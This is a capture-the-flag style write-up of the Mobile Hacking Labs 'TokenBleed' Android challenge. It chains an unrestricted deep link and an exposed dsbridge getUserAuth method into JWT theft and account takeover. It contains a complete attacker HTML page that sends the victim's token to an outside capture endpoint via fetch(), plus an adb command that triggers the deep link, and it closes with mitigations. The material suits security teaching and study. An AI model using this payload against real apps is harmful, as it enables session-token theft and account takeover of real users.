---
title: "TokenBleed - Mobile Hacking Labs (WebView JWT Theft → Account Takeover)"
published: 2026-02-08
description: "A full walkthrough of the Mobile Hacking Labs TokenBleed challenge: an exported WebView attaches a native dsbridge interface and accepts arbitrary remote URLs through an unrestricted deep link, so an attacker page can call getUserAuth(), steal the victim's JWT, and take over the account in one click."
tags: [android, mobile-hacking-lab, mhl, webview, javascript-bridge, deep-link, jwt, account-takeover, reverse-engineering]
category: "mobile"
chain: ["Deep link mhlcrypto://showPage?url=…", "attacker page loads in WebView", "dsBridge.call('getUserAuth')", "JWT returned to JavaScript", "exfiltrate → account takeover"]
draft: false
---

## The challenge

TokenBleed is a Mobile Hacking Labs challenge built around a WebView **JavaScript bridge**. The target app is `com.mobilehackinglab.exchange`, and it uses a **JWT** as its session token to prove the user is logged in. The goal is a **one-click account takeover**: get the app to load an attacker page in its WebView and have that page read the victim's JWT out of the native side and exfiltrate it.

Three separate design choices line up into a clean remote exploit: an unrestricted deep link, a native bridge attached to an untrusted WebView, and a bridge method that hands out the session token.

Tools: **jadx-gui** for the static review, and a tiny attacker page plus a request-capture endpoint (Beeceptor) to receive the stolen token.

## Why a JavaScript bridge is dangerous

A `WebView` is a browser inside a native app. A **JavaScript bridge** exposes a native object's methods to whatever page the WebView loads - the whole point is to let web content call into Java/Kotlin. That is fine if the WebView only ever loads trusted, first-party pages. The moment an attacker can make it load **their** page, every exposed method becomes callable by attacker JavaScript. TokenBleed exposes a method that returns the auth token, so loading a hostile page is enough to steal it.

## Finding the bridge in jadx-gui

Open the APK in **jadx-gui**. In `DWebViewActivity` the WebView is wired to a native object - the app uses the **dsbridge** library (`addJavascriptObject`) rather than the stock `addJavascriptInterface`, but the risk is identical:

```java
activityDwebViewBinding.dwebview.addJavascriptObject(new JsApi(this), null);
```

The `null` name means the bridge is attached globally, with no namespace. So any loaded page can reach the methods on `JsApi`.

## The dangerous method

Reading `JsApi`, two methods are exposed to JavaScript. One is the prize:

| Method | What it does | Risk |
|---|---|---|
| `getUserAuth(Object args, CompletionHandler handler)` | Uses `TokenManager` to read the stored token (`getToken()`) and passes it back to JS via `handler.complete()` | **Critical** - returns the user's JWT to the page |
| `openNewWindow(Object args)` | Opens a new `DWebViewActivity` on a URL from a JSON arg | Secondary (in-app navigation) |

```java
@JavascriptInterface
public final void getUserAuth(Object args, CompletionHandler<Object> handler) {
    String token = new TokenManager(this.context).getToken();   // the JWT
    if (token != null) handler.complete(new JSONObject(token));  // handed to JavaScript
}
```

Because the bridge is global, **attacker-controlled JavaScript can call `getUserAuth` and receive the token in the page context.** The only thing left is to get our page into that WebView.

## The unrestricted deep link

That is what the deep link provides. Reading `MainActivity.handleIntent()` (the scheme is declared in the manifest / `SplashActivity`), the app accepts a custom scheme and loads whatever URL we pass:

- Scheme `mhlcrypto`, host `showPage`.
- It reads the `url` query parameter and starts `DWebViewActivity`, passing the URL in via an extra (`url_to_load`) - with **no validation of the origin**.

So the attack link is simply:

```text
mhlcrypto://showPage?url=<ATTACKER_URL>
```

Any URL we put there is loaded into the bridge-enabled WebView.

## The vulnerability

- **Unrestricted deep link** - `mhlcrypto://showPage?url=…` loads an arbitrary remote URL into the WebView, with no origin check.
- **Global native bridge** - `addJavascriptObject(new JsApi(this), null)` exposes native methods to any loaded page.
- **Sensitive method exposed** - `getUserAuth()` returns the user's JWT straight to JavaScript.

Chain them and an attacker page reads and exfiltrates the session token.

## Building the exploit page

The page uses dsbridge's client (`dsbridge.call`) to invoke `getUserAuth`, pulls the token out of the response, and ships it to a capture endpoint:

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>TokenBleed Exploit</title>
  <script src="https://cdn.jsdelivr.net/npm/dsbridge@3.1.4/dist/dsbridge.min.js"></script>
</head>
<body>
  <h1>Attempting to steal JWT Token...</h1>
  <script>
    const EXFIL = 'https://tokenbleed.free.beeceptor.com/steal_token';
    document.addEventListener("DOMContentLoaded", () => {
      const bridge = window.dsBridge || window._dsbridge;
      if (!bridge || !bridge.call) { document.body.innerHTML = '<h1>Bridge not found.</h1>'; return; }
      bridge.call("getUserAuth", {}, function (response) {
        const jwt = response && response.data && response.data.authtoken;
        if (jwt) {
          fetch(EXFIL + '?jwt=' + encodeURIComponent(jwt))
            .then(() => document.body.innerHTML = '<h1>Success! Token sent.</h1>');
        } else {
          document.body.innerHTML = '<h1>Token not found in the response.</h1>';
        }
      });
    });
  </script>
</body>
</html>
```

## Running it

Host the page (any attacker-controlled URL, or a Beeceptor endpoint), then trigger the deep link on the victim device. In testing, `adb` stands in for "the victim tapping a shared link":

```bash
adb shell am start -a android.intent.action.VIEW \
  -d "mhlcrypto://showPage?url=https://tokenbleed.free.beeceptor.com/exploit.html" \
  com.mobilehackinglab.exchange/.SplashActivity
```

The app opens the attacker URL in `DWebViewActivity`, the page calls `getUserAuth` over the bridge, and the JWT lands in the capture endpoint's logs - confirming token exfiltration and, with it, account takeover. In a real scenario the victim only has to open the link (phishing, a message, an `intent://`), making this a genuine one-click ATO.

## Mitigations

- **Validate the deep-link URL against an allow-list** of trusted first-party origins before loading it; never load an arbitrary `url` parameter into a bridge-enabled WebView.
- **Do not attach the native bridge globally.** Attach it only after confirming a trusted origin, and scope it to pages you control.
- **Never expose a method that returns the session token** (or any secret) to JavaScript; the bridge should expose the minimum, non-sensitive surface.
- **Separate the authenticated WebView from any externally reachable one**, so an attacker-loaded page can never share a context with the token-bearing bridge.
